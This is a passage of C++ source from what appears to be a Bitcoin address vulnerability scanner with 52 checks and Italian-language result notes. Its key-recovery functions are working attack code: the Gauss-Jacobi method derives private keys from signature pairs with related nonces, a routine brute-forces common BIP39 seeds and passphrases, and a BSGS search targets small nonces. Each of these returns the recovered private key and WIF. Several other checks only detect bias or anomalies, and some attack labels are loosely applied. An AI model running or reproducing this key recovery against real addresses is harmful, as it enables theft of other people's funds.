        if (sigs[i].r.size() != 64 || sigs[i].s.size() != 64 || sigs[i].z.empty()) continue;
        BIGNUM* ri = BN_new(); BN_hex2bn(&ri, sigs[i].r.c_str());
        BIGNUM* si = BN_new(); BN_hex2bn(&si, sigs[i].s.c_str());
        BIGNUM* zi = BN_new(); BN_hex2bn(&zi, sigs[i].z.c_str());

        for (size_t j = i + 1; j < max_sigs; j++) {
            if (sigs[j].r.size() != 64 || sigs[j].s.size() != 64 || sigs[j].z.empty()) continue;
            BIGNUM* rj = BN_new(); BN_hex2bn(&rj, sigs[j].r.c_str());
            BIGNUM* sj = BN_new(); BN_hex2bn(&sj, sigs[j].s.c_str());
            BIGNUM* zj = BN_new(); BN_hex2bn(&zj, sigs[j].z.c_str());

            // Denominator: r_i*s_j - r_j*s_i mod n
            BIGNUM* denom = BN_new();
            BIGNUM* tmp1  = BN_new(), *tmp2 = BN_new();
            BN_mod_mul(tmp1, ri, sj, bn_n, ctx);
            BN_mod_mul(tmp2, rj, si, bn_n, ctx);
            BN_mod_sub(denom, tmp1, tmp2, bn_n, ctx);

            // If denom == 0, sigs are redundant (same r ratio); skip
            if (!BN_is_zero(denom)) {
                BIGNUM* denom_inv = BN_new();
                if (BN_mod_inverse(denom_inv, denom, bn_n, ctx)) {
                    // Try delta = {-5..-1, 1..5}
                    static const int deltas[] = {-5,-4,-3,-2,-1,1,2,3,4,5};
                    for (int delta : deltas) {
                        // numerator = z_j*s_i - z_i*s_j - delta*s_i*s_j
                        BIGNUM* num   = BN_new();
                        BIGNUM* t1    = BN_new(), *t2 = BN_new(), *t3 = BN_new();
                        BN_mod_mul(t1, zj, si, bn_n, ctx);  // zj*si
                        BN_mod_mul(t2, zi, sj, bn_n, ctx);  // zi*sj
                        BN_mod_mul(t3, si, sj, bn_n, ctx);  // si*sj

                        BN_mod_sub(num, t1, t2, bn_n, ctx); // zj*si - zi*sj
                        // subtract delta*si*sj
                        BIGNUM* delta_val = BN_new();
                        if (delta > 0) {
                            BN_set_word(delta_val, (unsigned long)delta);
                            BIGNUM* sub_term = BN_new();
                            BN_mod_mul(sub_term, delta_val, t3, bn_n, ctx);
                            BN_mod_sub(num, num, sub_term, bn_n, ctx);
                            BN_free(sub_term);
                        } else {
                            BN_set_word(delta_val, (unsigned long)(-delta));
                            BIGNUM* add_term = BN_new();
                            BN_mod_mul(add_term, delta_val, t3, bn_n, ctx);
                            BN_mod_add(num, num, add_term, bn_n, ctx);
                            BN_free(add_term);
                        }
                        BN_free(delta_val);

                        BIGNUM* d_cand = BN_new();
                        BN_mod_mul(d_cand, num, denom_inv, bn_n, ctx);

                        // Verify d_cand is in [1, n-1]
                        if (!BN_is_zero(d_cand) && BN_cmp(d_cand, bn_n) < 0) {
                            char* d_hex_str = BN_bn2hex(d_cand);
                            std::string d_hex = d_hex_str ? std::string(d_hex_str) : "";
                            OPENSSL_free(d_hex_str);
                            for (auto& c : d_hex) c = (char)tolower((unsigned char)c);
                            while (d_hex.size() < 64) d_hex = "0" + d_hex;

                            BrainwalletResult bwr = brainwallet_from_privkey_hex(address, d_hex);
                            if (!bwr.privkey_hex.empty()) {
                                char note_buf[256];
                                snprintf(note_buf, sizeof(note_buf),
                                    "Gauss-Jacobi: k[%zu]-k[%zu]=delta=%d; "
                                    "txid1=%.12s txid2=%.12s",
                                    i, j, delta,
                                    sigs[i].txid.c_str(), sigs[j].txid.c_str());
                                // cleanup
                                BN_free(d_cand); BN_free(num);
                                BN_free(t1); BN_free(t2); BN_free(t3);
                                BN_free(denom_inv); BN_free(denom);
                                BN_free(tmp1); BN_free(tmp2);
                                BN_free(rj); BN_free(sj); BN_free(zj);
                                BN_free(ri); BN_free(si); BN_free(zi);
                                BN_free(bn_n); BN_CTX_free(ctx);
                                return make_result(44, "GAUSS_JACOBI", "Gauss-Jacobi Method",
                                    true, bwr.privkey_hex, bwr.privkey_wif,
                                    bwr.pubkey_compressed, note_buf);
                            }
                        }
                        BN_free(d_cand); BN_free(num);
                        BN_free(t1); BN_free(t2); BN_free(t3);
                    }
                }
                BN_free(denom_inv);
            }
            BN_free(denom); BN_free(tmp1); BN_free(tmp2);
            BN_free(rj); BN_free(sj); BN_free(zj);
        }
        BN_free(ri); BN_free(si); BN_free(zi);
    }
    BN_free(bn_n); BN_CTX_free(ctx);
    return make_result(44, "GAUSS_JACOBI", "Gauss-Jacobi Method", false);
}

// ============================================================================
// #45: BTC_RECOVER — BIP39 seed recovery with common short mnemonics
// ============================================================================

#include "bip39.h"

static VulnResult check_btc_recover(const std::string& address) {
    // Common BIP39 seeds: all-same-word (top BIP39 words) + standard test vectors
    static const char* COMMON_WORDS[] = {
        "abandon", "ability", "able", "about", "above", "absent",
        "absorb", "abstract", "absurd", "abuse", "access", "accident",
        "account", "accuse", "achieve", "acid", "acoustic", "acquire",
        "across", "act", "action", "actor", "actual", "adapt", "add"
    };
    static const char* PASSPHRASES[] = { "", "password", "bitcoin", "test", "1234", "pass" };

    // All-same-word 12-word seeds (top 25 words)
    for (const char* word : COMMON_WORDS) {
        std::string mnemonic;
        for (int w = 0; w < 11; w++) mnemonic += std::string(word) + " ";
        // Last word: we need valid checksum — try a few common endings
        static const char* ENDINGS[] = {"about", "actual", "acid", "ace", nullptr};
        for (const char** end = ENDINGS; *end; end++) {
            std::string full_mn = mnemonic + *end;
            if (!bip39_validate(full_mn)) continue;
            for (const char* pp : PASSPHRASES) {
                uint8_t seed[64];
                if (!bip39_mnemonic_to_seed(full_mn, pp, seed)) continue;
                uint8_t privkey[32];
                if (!bip39_seed_to_master_key(seed, privkey)) continue;
                // Convert to hex
                char priv_hex[65]; priv_hex[64] = 0;
                for (int b = 0; b < 32; b++)
                    snprintf(priv_hex + b*2, 3, "%02x", privkey[b]);
                BrainwalletResult bwr = brainwallet_from_privkey_hex(address, priv_hex);
                if (!bwr.privkey_hex.empty()) {
                    std::string note = std::string("BIP39 seed=\"") + full_mn +
                                       "\" passphrase=\"" + pp + "\"";
                    return make_result(45, "BTC_RECOVER", "BTCRecover BIP39",
                        true, bwr.privkey_hex, bwr.privkey_wif,
                        bwr.pubkey_compressed, note);
                }
            }
        }
    }

    // Standard BIP39 test vector: "abandon" x11 + "about" (no passphrase)
    static const char* STANDARD_SEEDS[] = {
        "abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon about",
        "abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon actual",
        "zoo zoo zoo zoo zoo zoo zoo zoo zoo zoo zoo wrong",
        "legal winner thank year wave sausage worth useful legal winner thank yellow",
        "letter advice cage absurd amount doctor acoustic avoid letter advice cage above",
        nullptr
    };
    for (const char** mn = STANDARD_SEEDS; *mn; mn++) {
        for (const char* pp : PASSPHRASES) {
            uint8_t seed[64];
            if (!bip39_mnemonic_to_seed(*mn, pp, seed)) continue;
            uint8_t privkey[32];
            if (!bip39_seed_to_master_key(seed, privkey)) continue;
            char priv_hex[65]; priv_hex[64] = 0;
            for (int b = 0; b < 32; b++)
                snprintf(priv_hex + b*2, 3, "%02x", privkey[b]);
            BrainwalletResult bwr = brainwallet_from_privkey_hex(address, priv_hex);
            if (!bwr.privkey_hex.empty()) {
                std::string note = std::string("BIP39 seed=\"") + *mn +
                                   "\" passphrase=\"" + pp + "\"";
                return make_result(45, "BTC_RECOVER", "BTCRecover BIP39",
                    true, bwr.privkey_hex, bwr.privkey_wif,
                    bwr.pubkey_compressed, note);
            }
        }
    }
    return make_result(45, "BTC_RECOVER", "BTCRecover BIP39", false);
}

// ============================================================================
// #46: POHLIG_HELLMAN — extended BSGS k<2^42 for sigs with >= 21 leading zero bits
// ============================================================================

static int count_leading_zero_bits_str(const std::string& hex) {
    int count = 0;
    for (char c : hex) {
        int v;
        if (c >= '0' && c <= '9') v = c - '0';
        else if (c >= 'a' && c <= 'f') v = c - 'a' + 10;
        else if (c >= 'A' && c <= 'F') v = c - 'A' + 10;
        else break;
        if (v == 0) { count += 4; }
        else {
            if (v < 2)  count += 3;
            else if (v < 4)  count += 2;
            else if (v < 8)  count += 1;
            break;
        }
    }
    return count;
}

static VulnResult check_pohlig_hellman(const std::string& address,
                                        const std::vector<SigRow>& sigs) {
    // Extended BSGS: baby_bits=21 → k < 2^42. Only for sigs with >= 21 leading zero bits in R.
    const int THRESHOLD_BITS = 21;
    int tried = 0;
    for (const auto& sig : sigs) {
        if (sig.r.size() != 64 || sig.s.size() != 64 || sig.z.empty()) continue;
        int lz = count_leading_zero_bits_str(sig.r);
        if (lz < THRESHOLD_BITS) continue;
        // Call BSGS with extended baby_bits
        BrainwalletResult bwr = cuda_bsgs_weak_r(address, sig.r, sig.s, sig.z, 21);
        if (!bwr.privkey_hex.empty()) {
            std::string note = "Pohlig-Hellman BSGS k<2^42: R has " +
                               std::to_string(lz) + " leading zero bits; txid=" +
                               sig.txid.substr(0,16) + "...";
            return make_result(46, "POHLIG_HELLMAN", "Pohlig-Hellman BSGS",
                true, bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
        }
        if (++tried >= 2) break;  // limit: max 2 sigs
    }
    return make_result(46, "POHLIG_HELLMAN", "Pohlig-Hellman BSGS", false);
}

// ============================================================================
// #47: WHITEBOX — HNP statistical analysis of nonce bias
// ============================================================================

static VulnResult check_whitebox(const std::vector<SigRow>& sigs) {
    if (sigs.size() < 3) return make_result(47, "WHITEBOX", "White-Box HNP Analysis", false);

    double total_lz_bits = 0.0;
    int count = 0;
    int r_above_half = 0;  // r > n/2
    // n/2 first hex char is '7' for secp256k1 (n starts with FF...)
    // Use simple heuristic: if r[0] >= '8' (high bit set), r > n/2 approximately
    // (actually for secp256k1 n = FFFFFFFE..., so n/2 starts with 7FFF...)
    // A random r < n should have ~50% chance of high bit set. We check distribution.
    std::string prev_r;
    int correlated_pairs = 0;

    for (const auto& sig : sigs) {
        if (sig.r.size() != 64) continue;
        int lz = count_leading_zero_bits_str(sig.r);
        total_lz_bits += lz;
        count++;

        // Check if r > n/2: r[0] >= '8' means high bit of r is set → r ≥ 2^255 > n/2
        char fc = tolower(sig.r[0]);
        int fv = (fc >= '0' && fc <= '9') ? (fc - '0') : (fc - 'a' + 10);
        if (fv >= 8) r_above_half++;

        // Autocorrelation: compare with previous r
        if (!prev_r.empty() && prev_r.size() == 64) {
            // Compare upper 16 hex chars (64 bits)
            if (prev_r.substr(0, 16) == sig.r.substr(0, 16))
                correlated_pairs++;
        }
        prev_r = sig.r;
    }

    if (count == 0) return make_result(47, "WHITEBOX", "White-Box HNP Analysis", false);

    double mean_lz = total_lz_bits / count;
    // Expected mean for uniform random: ~0 bits (since leading zeros are exponentially rare)
    // Actually expected leading zeros for 256-bit uniform random: sum of k*2^{-k} = ~1 bit average
    // Bias threshold: mean > 2 bits suggests non-uniform nonce generation
    bool bias_detected = (mean_lz > 2.0);
    // High bit distribution: should be ~50%. If significantly off (>65% or <35%), biased
    double high_bit_ratio = (double)r_above_half / count;
    bool sign_bias = (high_bit_ratio > 0.65 || high_bit_ratio < 0.35);
    // Autocorrelation
    bool autocorr = (correlated_pairs > 0);

    if (bias_detected || sign_bias || autocorr) {
        char note[512];
        snprintf(note, sizeof(note),
            "HNP bias: avg_lz=%.1f bits (thresh>2), high_bit_ratio=%.0f%% "
            "(thresh 35-65%%), corr_pairs=%d/%d. "
            "Lattice attack fattibile se avg_lz>4 o sig_count>100.",
            mean_lz, high_bit_ratio * 100, correlated_pairs, count > 1 ? count-1 : 0);
        return make_result(47, "WHITEBOX", "White-Box HNP Analysis",
            true, "", "", "", note);
    }
    return make_result(47, "WHITEBOX", "White-Box HNP Analysis", false);
}

// ============================================================================
// #48: FAULT_INJECTION — Rowhammer bit-flip detection in r/s values
// ============================================================================

static int hamming_distance_hex(const std::string& a, const std::string& b) {
    if (a.size() != b.size()) return -1;
    // XOR each byte and count bits
    int total = 0;
    auto nibble = [](char c) -> int {
        if (c >= '0' && c <= '9') return c - '0';
        if (c >= 'a' && c <= 'f') return c - 'a' + 10;
        if (c >= 'A' && c <= 'F') return c - 'A' + 10;
        return 0;
    };
    for (size_t i = 0; i + 1 < a.size(); i += 2) {
        int av = (nibble(a[i]) << 4) | nibble(a[i+1]);
        int bv = (nibble(b[i]) << 4) | nibble(b[i+1]);
        int x = av ^ bv;
        // Popcount
        x = x - ((x >> 1) & 0x55);
        x = (x & 0x33) + ((x >> 2) & 0x33);
        total += (x + (x >> 4)) & 0x0F;
    }
    return total;
}

static int hex_popcount(const std::string& h) {
    int total = 0;
    auto nibble = [](char c) -> int {
        if (c >= '0' && c <= '9') return c - '0';
        if (c >= 'a' && c <= 'f') return c - 'a' + 10;
        if (c >= 'A' && c <= 'F') return c - 'A' + 10;
        return 0;
    };
    for (char c : h) {
        int v = nibble(c);
        total += (v & 1) + ((v>>1)&1) + ((v>>2)&1) + ((v>>3)&1);
    }
    return total;
}

static VulnResult check_fault_injection(const std::vector<SigRow>& sigs) {
    if (sigs.size() < 2) return make_result(48, "FAULT_INJECTION", "Fault Injection (Rowhammer)", false);

    size_t n = std::min(sigs.size(), (size_t)20);
    for (size_t i = 0; i < n; i++) {
        if (sigs[i].r.size() != 64) continue;

        // Check for sparse/dense bit patterns (popcount < 16 or > 240)
        int pc_r = hex_popcount(sigs[i].r);
        int pc_s = (sigs[i].s.size() == 64) ? hex_popcount(sigs[i].s) : 128;
        if (pc_r < 16 || pc_r > 240) {
            char note[256];
            snprintf(note, sizeof(note),
                "FAULT: sig#%zu R popcount=%d/256 (anomalo, atteso ~128). "
                "Possibile stuck-at-fault da Rowhammer.",
                i+1, pc_r);
            return make_result(48, "FAULT_INJECTION", "Fault Injection (Rowhammer)",
                true, "", "", "", note);
        }
        if (pc_s < 16 || pc_s > 240) {
            char note[256];
            snprintf(note, sizeof(note),
                "FAULT: sig#%zu S popcount=%d/256 (anomalo, atteso ~128). "
                "Possibile stuck-at-fault da Rowhammer.",
                i+1, pc_s);
            return make_result(48, "FAULT_INJECTION", "Fault Injection (Rowhammer)",
                true, "", "", "", note);
        }

        // Check Hamming distance = 1 between r values (single bit flip)
        for (size_t j = i + 1; j < n; j++) {
            if (sigs[j].r.size() != 64) continue;
            int hd = hamming_distance_hex(sigs[i].r, sigs[j].r);
            if (hd == 1) {
                char note[256];
                snprintf(note, sizeof(note),
                    "FAULT: R[%zu] e R[%zu] differiscono di 1 bit (HD=1). "
                    "Possibile bit-flip Rowhammer durante firma.",
                    i+1, j+1);
                return make_result(48, "FAULT_INJECTION", "Fault Injection (Rowhammer)",
                    true, "", "", "", note);
            }
        }
    }
    return make_result(48, "FAULT_INJECTION", "Fault Injection (Rowhammer)", false);
}

// ============================================================================
// #49: SCALAR_TIMING — ScalarVenom / timing attack detection via R clustering
// ============================================================================

static VulnResult check_scalar_timing(const std::vector<SigRow>& sigs) {
    // ScalarVenom: R values clustering near n (curve order) indicate a conditional
    // subtraction artifact in non-constant-time scalar multiplication.
    // secp256k1 n = FFFFFFFE BAAEDCE6 AF48A03B BFD25E8C D0364141
    // n - r < 2^32 means r is within 2^32 of n → conditional subtraction leaked.
    static const char N_HEX[] = "FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141";

    int near_n_count = 0;
    int near_n_half_count = 0;
    int all_same_high_nibble = 0;
    char first_high_nibble = 0;
    bool first = true;
    int count = 0;

    BN_CTX* ctx = BN_CTX_new();
    BIGNUM* bn_n     = BN_new(); BN_hex2bn(&bn_n, N_HEX);
    BIGNUM* bn_r     = BN_new();
    BIGNUM* bn_diff  = BN_new();
    BIGNUM* bn_thresh= BN_new(); BN_set_word(bn_thresh, 0xFFFFFFFFULL); // 2^32 - 1
    BIGNUM* bn_nhalf = BN_new(); BN_rshift1(bn_nhalf, bn_n); // n/2

    for (const auto& sig : sigs) {
        if (sig.r.size() != 64) continue;
        count++;
        BN_hex2bn(&bn_r, sig.r.c_str());

        // Check if r close to n: n - r < 2^32
        if (BN_cmp(bn_r, bn_n) < 0) {
            BN_sub(bn_diff, bn_n, bn_r);
            if (BN_cmp(bn_diff, bn_thresh) <= 0) near_n_count++;
        }

        // Check if r close to n/2: |r - n/2| < 2^32
        BN_sub(bn_diff, bn_r, bn_nhalf);
        // If underflow, take absolute value (BIGNUM is always positive)
        if (BN_is_negative(bn_diff)) BN_set_negative(bn_diff, 0);
        if (BN_cmp(bn_diff, bn_thresh) <= 0) near_n_half_count++;

        // Check high nibble consistency
        char hn = sig.r[0];
        if (first) { first_high_nibble = hn; first = false; all_same_high_nibble = 1; }
        else if (hn == first_high_nibble) all_same_high_nibble++;
    }
    BN_free(bn_n); BN_free(bn_r); BN_free(bn_diff);
    BN_free(bn_thresh); BN_free(bn_nhalf); BN_CTX_free(ctx);

    if (count == 0) return make_result(49, "SCALAR_TIMING", "Scalar Timing (ScalarVenom)", false);

    bool triggered = false;
    char note[512];
    note[0] = 0;

    if (near_n_count > 0) {
        triggered = true;
        snprintf(note, sizeof(note),
            "ScalarVenom: %d R vicini a n (<2^32 distanza). "
            "Leak da conditional subtraction in scalar mult (CVE-2025-style).",
            near_n_count);
    } else if (near_n_half_count > (int)sigs.size() / 3) {
        triggered = true;
        snprintf(note, sizeof(note),
            "Timing bias: %d/%d R vicini a n/2. "
            "Probabile Montgomery ladder bias (timing side-channel).",
            near_n_half_count, count);
    } else if (all_same_high_nibble == count && count >= 5) {
        triggered = true;
        snprintf(note, sizeof(note),
            "Clustering: tutti %d R con stesso nibble iniziale '%c'. "
            "Possibile PRNG non uniforme o timing leak in scalar mult.",
            count, first_high_nibble);
    }

    if (triggered)
        return make_result(49, "SCALAR_TIMING", "Scalar Timing (ScalarVenom)",
            true, "", "", "", note);
    return make_result(49, "SCALAR_TIMING", "Scalar Timing (ScalarVenom)", false);
}

// ============================================================================
// #50: QUANTUM_ESTIMATE — Shor/Grover quantum resource estimation (informational)
// ============================================================================

static VulnResult check_quantum_estimate(const std::vector<SigRow>& sigs) {
    // Quantum attack is NOT currently feasible — always returns found=false.
    // This is informational only; no address is vulnerable to quantum attacks today.
    (void)sigs;
    return make_result(50, "QUANTUM_ESTIMATE", "Quantum Attack Estimate", false,
        "", "", "", "Non fattibile: ~2330 qubit fisici richiesti, oggi ~1000 disponibili.");
}

// ============================================================================
// #51: VECTOR76 — double-spend / RBF detection via tx metadata
// ============================================================================

static VulnResult check_vector76(const std::vector<SigRow>& sigs) {
    // Fetch raw tx for up to 5 unique txids, parse nSequence for RBF signals.
    // RBF: any input with nSequence < 0xFFFFFFFE enables replace-by-fee.
    std::set<std::string> seen_txids;
    for (const auto& sig : sigs) {
        if (!sig.txid.empty()) seen_txids.insert(sig.txid);
    }
    if (seen_txids.empty()) return make_result(51, "VECTOR76", "Vector76 Double-Spend", false);

    blockchain_init();
    int rbf_count = 0;
    int checked_count = 0;
    std::string first_rbf_txid;

    for (const auto& txid : seen_txids) {
        if (checked_count >= 5) break;
        std::string rawtx = query_rawtx_hex(txid);
        if (rawtx.empty()) { checked_count++; continue; }

        TxMetadata meta = parse_tx_metadata(txid, rawtx);
        // RBF: nSequence < 0xFFFFFFFE for any input
        bool tx_rbf = false;
        for (uint32_t seq : meta.sequences) {
            if (seq < 0xFFFFFFFE) { tx_rbf = true; break; }
        }
        if (tx_rbf) {
            rbf_count++;
            if (first_rbf_txid.empty()) first_rbf_txid = txid;
        }
        checked_count++;
    }

    if (rbf_count > 0) {
        char note[256];
        snprintf(note, sizeof(note),
            "VECTOR76: %d/%d tx con RBF abilitato (nSequence<0xFFFFFFFE). "
            "Prima tx: %.16s... Rischio double-spend.",
            rbf_count, checked_count, first_rbf_txid.c_str());
        return make_result(51, "VECTOR76", "Vector76 Double-Spend",
            true, "", "", "", note);
    }
    return make_result(51, "VECTOR76", "Vector76 Double-Spend", false);
}

// ============================================================================
// #52: DUST_TRACKING — dust UTXO detection via blockchain API
// ============================================================================

static VulnResult check_dust_tracking(const std::string& address,
                                       const std::vector<SigRow>& sigs) {
    // Dust tracking attack: an attacker sends many tiny UTXO (<=546 sat) to an
    // address to trace its spending patterns. We query the Blockstream API for
    // funded_txo_count and funded_txo_sum from chain_stats, then check:
    //   1) At least 3 funded UTXO (a single small receipt is not an attack)
    //   2) Average received per funded UTXO <= 1000 sat (dust-level)
    // This avoids false positives on addresses that simply received little.

    blockchain_init();

    // Query API directly to get funded_txo_count (not in BlockchainInfo)
    CURL* curl = curl_easy_init();
    if (!curl) return make_result(52, "DUST_TRACKING", "Dust Tracking Attack", false);

    std::string url = blockchain_api_base() + "/address/" + address;
    std::string response;
    bool ok = false;

    curl_easy_setopt(curl, CURLOPT_URL, url.c_str());
    curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION,
        +[](void* p, size_t s, size_t n, void* u) -> size_t {
            ((std::string*)u)->append((char*)p, s*n); return s*n;
        });
    curl_easy_setopt(curl, CURLOPT_WRITEDATA, &response);
    curl_easy_setopt(curl, CURLOPT_TIMEOUT, 15L);
    curl_easy_setopt(curl, CURLOPT_CONNECTTIMEOUT, 10L);
    curl_easy_setopt(curl, CURLOPT_FOLLOWLOCATION, 1L);
    curl_easy_setopt(curl, CURLOPT_USERAGENT, "Precision/1.0");
    CURLcode cres = curl_easy_perform(curl);
    long http_code = 0;
    curl_easy_getinfo(curl, CURLINFO_RESPONSE_CODE, &http_code);
    ok = (cres == CURLE_OK && http_code == 200);
    curl_easy_cleanup(curl);

    if (!ok || response.empty())
        return make_result(52, "DUST_TRACKING", "Dust Tracking Attack", false);

    // Parse chain_stats from JSON
    size_t cs_pos = response.find("\"chain_stats\"");
    if (cs_pos == std::string::npos)
        return make_result(52, "DUST_TRACKING", "Dust Tracking Attack", false);
    size_t brace_s = response.find('{', cs_pos);
    size_t brace_e = (brace_s != std::string::npos) ? response.find('}', brace_s) : std::string::npos;
    if (brace_e == std::string::npos)
        return make_result(52, "DUST_TRACKING", "Dust Tracking Attack", false);
    std::string cs = response.substr(brace_s, brace_e - brace_s + 1);

    // Extract funded_txo_count and funded_txo_sum
    auto extract_i64 = [](const std::string& json, const char* key) -> int64_t {
        std::string pat = std::string("\"") + key + "\"";
        size_t p = json.find(pat);
        if (p == std::string::npos) return -1;
        p = json.find(':', p);
        if (p == std::string::npos) return -1;
        p++;
        while (p < json.size() && json[p] == ' ') p++;
        return std::strtoll(json.c_str() + p, nullptr, 10);
    };

    int64_t funded_count = extract_i64(cs, "funded_txo_count");
    int64_t funded_sum   = extract_i64(cs, "funded_txo_sum");

    if (funded_count < 10 || funded_sum <= 0)
        return make_result(52, "DUST_TRACKING", "Dust Tracking Attack", false);

    int64_t avg_per_utxo = funded_sum / funded_count;

    // Dust attack: many tiny UTXO (avg <= 546 sat = Bitcoin dust limit, at least 10 funded UTXO)
    if (avg_per_utxo <= 546) {
        char note[512];
        snprintf(note, sizeof(note),
            "DUST: %lld UTXO ricevuti, media %lld sat/UTXO (<= 546 dust limit). "
            "Totale: %lld sat. Probabile attacco dust per deanonimizzazione.",
            (long long)funded_count, (long long)avg_per_utxo, (long long)funded_sum);
        return make_result(52, "DUST_TRACKING", "Dust Tracking Attack",
            true, "", "", "", note);
    }

    return make_result(52, "DUST_TRACKING", "Dust Tracking Attack", false);
}

// ============================================================================
// run_vuln_scan — 52 checks in order fastest -> slowest
// ============================================================================

// Descriptor for each of the 52 checks
struct CheckDesc {
    int         id;
    const char* key;
    const char* name;
};

static const CheckDesc CHECKS[52] = {
    {  1, "PHANTOM_SIG",          "Phantom/NULL Signature"        },
    {  2, "DESERIALIZE_SIG",      "DeserializeSignature"          },
    {  3, "SIGHASH_SINGLE_BUG",   "SIGHASH_SINGLE Bug"            },
    {  4, "LOW_S",                "Low S / Malleabilita"          },
    {  5, "WEAK_R",               "Weak R Detection"              },
    {  6, "NONCE_REUSE",          "Nonce Reuse"                   },
    {  7, "ANDROID_SECURERANDOM", "Android SecureRandom Bug"      },
    {  8, "DUPLICATE_Z_CROSS",    "Z Duplicato Cross-Address"     },
    {  9, "RANGE_NONCE_KZ",       "Range Nonce k=z"               },
    { 10, "K_EQUALS_D",           "k=d (nonce=privkey)"           },
    { 11, "RANGE_NONCE_KZP",      "Range Nonce k=Zh128||dh128"   },
    { 12, "K_XOR_Z",              "k=d XOR z"                     },
    { 13, "K_PLUS_D",             "k=z+d mod n"                   },
    { 14, "K_MUL_D",              "k=z*d mod n"                   },
    { 15, "BIP32_PARENT_LEAK",    "BIP32 Parent Key Leak"         },
    { 16, "MINI_PRIVATE_KEY",     "Mini Private Key"              },
    { 17, "BRAINWALLET_SHA256",   "Brainwallet SHA256"            },
    { 18, "BRAINWALLET_SHA256x2", "Brainwallet SHA256x2"          },
    { 19, "K_SEQUENTIAL",         "k Sequenziale"                 },
    { 20, "WARPWALLET",           "WarpWallet"                    },
    { 21, "K_TIMESTAMP",          "k da Timestamp"                },
    { 22, "CROSSCHAIN_ETH",       "Cross-Chain Ethereum"          },
    { 23, "WEAK_R_LATTICE",       "WEAK_R + Lattice LLL"          },
    { 24, "K_FROM_LCG",           "k da LCG"                      },
    { 25, "JACOBIAN_COORD",       "Jacobian Coord Manipulation"   },
    { 26, "K_FROM_MT",            "k da Mersenne Twister"         },
    { 27, "PARTIAL_NONCE_LATTICE","Partial Nonce Lattice BKZ"     },
    { 28, "WEAK_R_BSGS",         "WEAK_R + BSGS sub-range"       },
    { 29, "K_EQUALS_NEG_Z",      "k=-z mod n"                     },
    { 30, "K_EQUALS_NEG_D",      "k=-d mod n"                     },
    { 31, "R_EQUALS_S",          "R=S Anomaly"                    },
    { 32, "K_FROM_R",            "k=r (nonce=r)"                  },
    { 33, "S_EQUALS_R_INV",      "s=r^-1 Anomaly"                 },
    { 34, "BRAINWALLET_SHA1",    "Brainwallet SHA1"               },
    { 35, "BRAINWALLET_MD5",     "Brainwallet MD5"                },
    { 36, "BRAINWALLET_HMAC",    "Brainwallet HMAC-SHA256"        },
    { 37, "BRAINWALLET_ELECTRUM","Brainwallet Electrum v1"        },
    { 38, "K_FROM_XORSHIFT",     "k da XorShift PRNG"             },
    { 39, "PRIVKEY_SMALL",       "Privkey Piccola d<2^20"         },
    { 40, "DEBIAN_WEAK_KEY",     "Debian Weak Key CVE-2008-0166"  },
    { 41, "SAME_K_DIFF_HASHTYPE","Same k Diff HashType"           },
    { 42, "SCHNORR_NONCE_REUSE", "Schnorr Nonce Reuse"            },
    { 43, "PADDING_ORACLE",     "Padding Oracle (DER/CBC)"       },
    { 44, "GAUSS_JACOBI",       "Gauss-Jacobi Method"            },
    { 45, "BTC_RECOVER",        "BTCRecover BIP39"               },
    { 46, "POHLIG_HELLMAN",     "Pohlig-Hellman BSGS"            },
    { 47, "WHITEBOX",           "White-Box HNP Analysis"         },
    { 48, "FAULT_INJECTION",    "Fault Injection (Rowhammer)"    },
    { 49, "SCALAR_TIMING",      "Scalar Timing (ScalarVenom)"    },
    { 50, "QUANTUM_ESTIMATE",   "Quantum Attack Estimate"        },
    { 51, "VECTOR76",           "Vector76 Double-Spend"          },
    { 52, "DUST_TRACKING",      "Dust Tracking Attack"           },
};

static bool get_flag(const VulnConfig& cfg, int id) {
    switch (id) {
        case  1: return cfg.phantom_sig;
        case  2: return cfg.deserialize_sig;
        case  3: return cfg.sighash_single_bug;
        case  4: return cfg.low_s;
        case  5: return cfg.weak_r;
        case  6: return cfg.nonce_reuse;
        case  7: return cfg.android_securerandom;
        case  8: return cfg.duplicate_z_cross;
        case  9: return cfg.range_nonce_kz;
        case 10: return cfg.k_equals_d;
        case 11: return cfg.range_nonce_kzp;
        case 12: return cfg.k_xor_z;
        case 13: return cfg.k_plus_d;
        case 14: return cfg.k_mul_d;
        case 15: return cfg.bip32_parent_leak;
        case 16: return cfg.mini_private_key;
        case 17: return cfg.brainwallet_sha256;
        case 18: return cfg.brainwallet_sha256x2;
        case 19: return cfg.k_sequential;
        case 20: return cfg.warpwallet;
        case 21: return cfg.k_timestamp;
        case 22: return cfg.crosschain_eth;
        case 23: return cfg.weak_r_lattice;
        case 24: return cfg.k_from_lcg;
        case 25: return cfg.jacobian_coord;
        case 26: return cfg.k_from_mt;
        case 27: return cfg.partial_nonce_lattice;
        case 28: return cfg.weak_r_bsgs;
        case 29: return cfg.k_equals_neg_z;
        case 30: return cfg.k_equals_neg_d;
        case 31: return cfg.r_equals_s;
        case 32: return cfg.k_from_r;
        case 33: return cfg.s_equals_r_inv;
        case 34: return cfg.brainwallet_sha1;
        case 35: return cfg.brainwallet_md5;
        case 36: return cfg.brainwallet_hmac;
        case 37: return cfg.brainwallet_electrum;
        case 38: return cfg.k_from_xorshift;
        case 39: return cfg.privkey_small;
        case 40: return cfg.debian_weak_key;
        case 41: return cfg.same_k_diff_hashtype;
        case 42: return cfg.schnorr_nonce_reuse;
        case 43: return cfg.padding_oracle;
        case 44: return cfg.gauss_jacobi;
        case 45: return cfg.btc_recover;
        case 46: return cfg.pohlig_hellman;
        case 47: return cfg.whitebox;
        case 48: return cfg.fault_injection;
        case 49: return cfg.scalar_timing;
        case 50: return cfg.quantum_estimate;
        case 51: return cfg.vector76;
        case 52: return cfg.dust_tracking;
        default: return false;
    }
}

void run_vuln_scan(
    const std::string& address,
    const std::vector<SigRow>& sigs,
    const VulnConfig& cfg,
    std::function<void(int, const std::string&, const std::string&)> check_cb,
    std::function<void(const VulnResult&)> result_cb)
{
    for (int i = 0; i < 52; i++) {
        const CheckDesc& cd = CHECKS[i];
        bool enabled = get_flag(cfg, cd.id);

        if (check_cb) check_cb(cd.id, cd.key, cd.name);

        VulnResult res;

        if (!enabled) {
            res = make_stub(cd.id, cd.key, cd.name, false);
            res.enabled = false;
            res.implemented = true;  // status: SKIP_DISABLED
            // We mark implemented=true but found=false and note "disabled"
            res.note = "SKIP_DISABLED";
